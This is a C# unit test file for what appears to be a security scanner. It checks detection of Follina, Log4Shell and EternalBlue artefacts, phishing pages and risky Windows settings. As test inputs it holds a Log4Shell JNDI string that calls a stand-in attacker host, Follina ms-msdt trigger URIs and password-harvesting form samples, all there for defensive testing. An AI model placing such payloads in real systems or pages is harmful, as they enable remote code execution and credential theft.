using System.Text;
using Manticore.Core;
using Manticore.Core.Detection;
using Manticore.Core.Models;
using Manticore.Core.ThreatManagement;
using Xunit;

namespace Manticore.Tests;

public class CveAndPhishingTests
{
    // --- CveExploitScanner -------------------------------------------------

    [Fact]
    public void CveScanner_DetectsFollinaMsdtUri()
    {
        var doc = Encoding.ASCII.GetBytes(
            "<html><body><a href=\"ms-msdt:%20id%20PCWDiag%20\\provider%20 inform\">open</a></body></html>");
        var hit = CveExploitScanner.Analyze(doc);
        Assert.NotNull(hit);
        Assert.Equal("CVE-2022-30190", hit!.Cve);
        Assert.Equal(ThreatSeverity.Critical, hit.Severity);
    }

    [Fact]
    public void CveScanner_DetectsLog4ShellJndiPayload()
    {
        var data = Encoding.ASCII.GetBytes("${jndi:ldap://attacker.example/a}");
        var hit = CveExploitScanner.Analyze(data);
        Assert.NotNull(hit);
        Assert.Equal("CVE-2021-44228", hit!.Cve);
    }

    [Fact]
    public void CveScanner_DetectsEternalBlueToolingArtefact()
    {
        var data = Encoding.ASCII.GetBytes("exploit framework module: EternalBlue target 10.0.0.5");
        var hit = CveExploitScanner.Analyze(data);
        Assert.NotNull(hit);
        Assert.Equal("CVE-2017-0144", hit!.Cve);
    }

    [Fact]
    public void CveScanner_DetectsUtf16LeArtefact()
    {
        var wide = Encoding.Unicode.GetBytes("run msdt.exe /enableinternet via search-ms:");
        var hit = CveExploitScanner.Analyze(wide);
        Assert.NotNull(hit);
    }

    [Fact]
    public void CveScanner_CleanFileReturnsNull()
    {
        Assert.Null(CveExploitScanner.Analyze(Encoding.ASCII.GetBytes("The quick brown fox jumps over the lazy dog.")));
        Assert.Null(CveExploitScanner.Analyze(Array.Empty<byte>()));
    }

    // --- PhishingDetector --------------------------------------------------

    [Fact]
    public void Phishing_FlagsPunycodeHomoglyphHost()
    {
        var data = Encoding.ASCII.GetBytes("<a href=\"https://xn--80ak6aa92e.tk/login\">verify</a>");
        var verdict = PhishingDetector.Analyze("page.html", data);
        Assert.True(verdict.IsPhishing);
        Assert.Contains(verdict.Reasons, r => r.Contains("punycode"));
    }

    [Fact]
    public void Phishing_FlagsBrandImpersonationOnSuspiciousTld()
    {
        var data = Encoding.ASCII.GetBytes("http://paypal.verify-account.top/signin please confirm");
        var verdict = PhishingDetector.Analyze("note.txt", data);
        Assert.True(verdict.IsPhishing);
        Assert.Contains(verdict.Reasons, r => r.Contains("paypal"));
    }

    [Fact]
    public void Phishing_FlagsPasswordFormPostingOverHttp()
    {
        var html = "<html><form action=\"http://secure-login.example.top/auth\" method=\"post\">" +
                   "<input type=\"password\" name=\"pw\"></form></html>";
        var verdict = PhishingDetector.Analyze("invoice.html", Encoding.ASCII.GetBytes(html));
        Assert.True(verdict.IsPhishing);
        Assert.Contains(verdict.Reasons, r => r.Contains("cleartext http"));
    }

    [Fact]
    public void Phishing_CleanBenignUrlIsNotFlagged()
    {
        Assert.False(PhishingDetector.Analyze("readme.txt",
            Encoding.ASCII.GetBytes("Docs: https://www.google.com/search?q=example and https://github.com")).IsPhishing);
    }

    [Fact]
    public void Phishing_RequiresStrongSignalEvenWithHighScore()
    {
        // weak signals alone (shortener + redirect param + port) never reach the verdict
        var data = Encoding.ASCII.GetBytes("see http://bit.ly:8443/?next=/page");
        Assert.False(PhishingDetector.Analyze("link.txt", data).IsPhishing);
    }

    // --- CveExposureMapper -------------------------------------------------

    [Fact]
    public void ExposureMapper_Smb1MapsEternalBlue()
    {
        var snapshot = new SecurityPostureSnapshot { Smb1Enabled = true };
        var exposures = CveExposureMapper.Map(snapshot);
        Assert.Contains(exposures, e => e.Cve == "CVE-2017-0144" && e.Severity == ThreatSeverity.Critical);
        Assert.All(exposures, e => Assert.Equal("smb1", e.HardeningId));
    }

    [Fact]
    public void ExposureMapper_RdpWithoutNlaMapsBlueKeep()
    {
        var snapshot = new SecurityPostureSnapshot { RdpEnabled = true, RdpNlaRequired = false };
        var exposures = CveExposureMapper.Map(snapshot);
        Assert.Contains(exposures, e => e.Cve == "CVE-2019-0708");
    }

    [Fact]
    public void ExposureMapper_StaleUpdatesMapZerologonAndSmbGhost()
    {
        var snapshot = new SecurityPostureSnapshot { WindowsUpdateDaysBehind = 120 };
        var exposures = CveExposureMapper.Map(snapshot);
        Assert.Contains(exposures, e => e.Cve == "CVE-2020-0796");
        Assert.Contains(exposures, e => e.Cve == "CVE-2020-1472");
        Assert.Contains(exposures, e => e.Cve == "CVE-2021-1675");
    }

    [Fact]
    public void ExposureMapper_HardenedSnapshotHasNoCveExposures()
    {
        var snapshot = new SecurityPostureSnapshot
        {
            Smb1Enabled = false, RdpEnabled = false,
            WindowsUpdateDaysBehind = 5, Tls10Enabled = false, Tls11Enabled = false,
        };
        Assert.Empty(CveExposureMapper.Map(snapshot));
    }

    [Fact]
    public void PostureReport_IncludesCveFindingsForExposedConfig()
    {
        var snapshot = new SecurityPostureSnapshot
        {
            Smb1Enabled = true, RdpEnabled = true, RdpNlaRequired = false,
            Listeners = Array.Empty<NetworkListenerInfo>(),
        };
        var report = new VulnerabilityPostureAnalyzer().Analyze(snapshot);
        Assert.Contains(report.Findings, f => f.Id == "cve.cve-2017-0144");
        Assert.Contains(report.Findings, f => f.Id == "cve.cve-2019-0708");
    }

    // --- engine end-to-end ---------------------------------------------------

    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-tests", Guid.NewGuid().ToString("N"));

    public CveAndPhishingTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    [Fact]
    public void Engine_FollinaDocumentIsDetected()
    {
        var path = Path.Combine(_dir, "follina-sample.html");
        File.WriteAllBytes(path, Encoding.ASCII.GetBytes(
            "<html><a href=\"ms-msdt:id%20PCWDiag\">click</a> hello world text</html>"));
        var engine = new ManticoreEngine(SignatureDatabaseForTests.Build());
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Contains("CVE-2022-30190", result.Threat!.ThreatName);
    }

    [Fact]
    public void Engine_PhishingPageIsDetected()
    {
        var path = Path.Combine(_dir, "phish-sample.html");
        File.WriteAllBytes(path, Encoding.ASCII.GetBytes(
            "<html><form action=\"http://paypa1.verify-acct.top/login\">" +
            "<input type=\"password\" name=\"pass\"></form></html>"));
        var engine = new ManticoreEngine(SignatureDatabaseForTests.Build());
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat);
        Assert.Equal("Phishing.Heuristic", result.Threat!.ThreatName);
    }
}
